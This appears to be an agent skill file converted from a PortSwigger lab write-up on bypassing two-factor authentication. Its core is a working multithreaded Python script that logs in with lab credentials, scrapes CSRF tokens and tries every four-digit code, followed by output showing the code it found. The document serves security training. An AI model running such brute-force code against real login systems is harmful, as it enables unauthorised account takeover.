---
id: challenge-2fa-bypass-using-a-brute-force-attack-d8e7e8
name: 2FA bypass using a brute-force attack
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: 2FA bypass using a brute-force attack! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [2fa bypass using a brute-force attack, csrf, unknown, bypass, brute-force, attack]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-a2f3bbabc6f7
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 2FA bypass using a brute-force attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-a2f3bbabc6f7.json` (`TECH-2650A1B40B2D4981`)
**Source validation:** `imported`

## When to use

- 2FA bypass using a brute-force attack
- csrf
- Unknown

## Steps

### 1. Exploitation

Login page: Login as user carlos: Let's try to type an incorrect security code: When we entered an incorrect security code, it'll display Incorrect security code. However, when I send the request again: A new session cookie will be set, and logs out. What if I send the request after that? session does not contain a CSRF token. Armed with above information, we can brute force the 2FA via a python script: Found carlos security code: 0867 Note: Since each entire session's GET and POST requests take

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
from bs4 import BeautifulSoup

def sendRequest(url, number):
    # Display current number and use \r to clear previous line
    print(f'[*] Trying number: {number}', end='\r')

    session = requests.Session()

    # Get login CSRF token
    login1Request = session.get(url + '/login')
    soup = BeautifulSoup(login1Request.text, 'html.parser')
    login1CsrfToken = soup.find('input', {'name': 'csrf'}).get('value')

    login1Data = {
        'csrf': login1CsrfToken,
        'username': 'carlos',
        'password': 'montoya'
    }
    
    # Login as user carlos
    login1RequestResponse = session.post(url + '/login', data=login1Data)

    # Get 2FA page CSRF token
    login2Request = session.get(url + '/login2')
    soup = BeautifulSoup(login2Request.text, 'html.parser')
    login2CsrfToken = soup.find('input', {'name': 'csrf'}).get('value')

    login2Data = {
        'csrf': login2CsrfToken,
        'mfa-code': number
    }

    # Enter 2FA code
    result = session.post(url + '/login2', data=login2Data)

    if 'Incorrect security code' not in result.text:
        print(f'[+] Found security code: {number}')

def main():
    url = 'https://0aa3005a0329b950c25d170a00dd0025.web-security-academy.net'

    # Generate number 0000 to 9999 into a list
    listNumbers = [f'{i:04d}' for i in range(10000)]

    for number in listNumbers:
        thread = Thread(target=sendRequest, args=(url, number))
        thread.start()

        # You can adjust how fast of each connection. 0.2s is recommended.
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# python3 brute_2facode.py [+] Found security code: 0867

## Placeholders to review

`CSRF`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
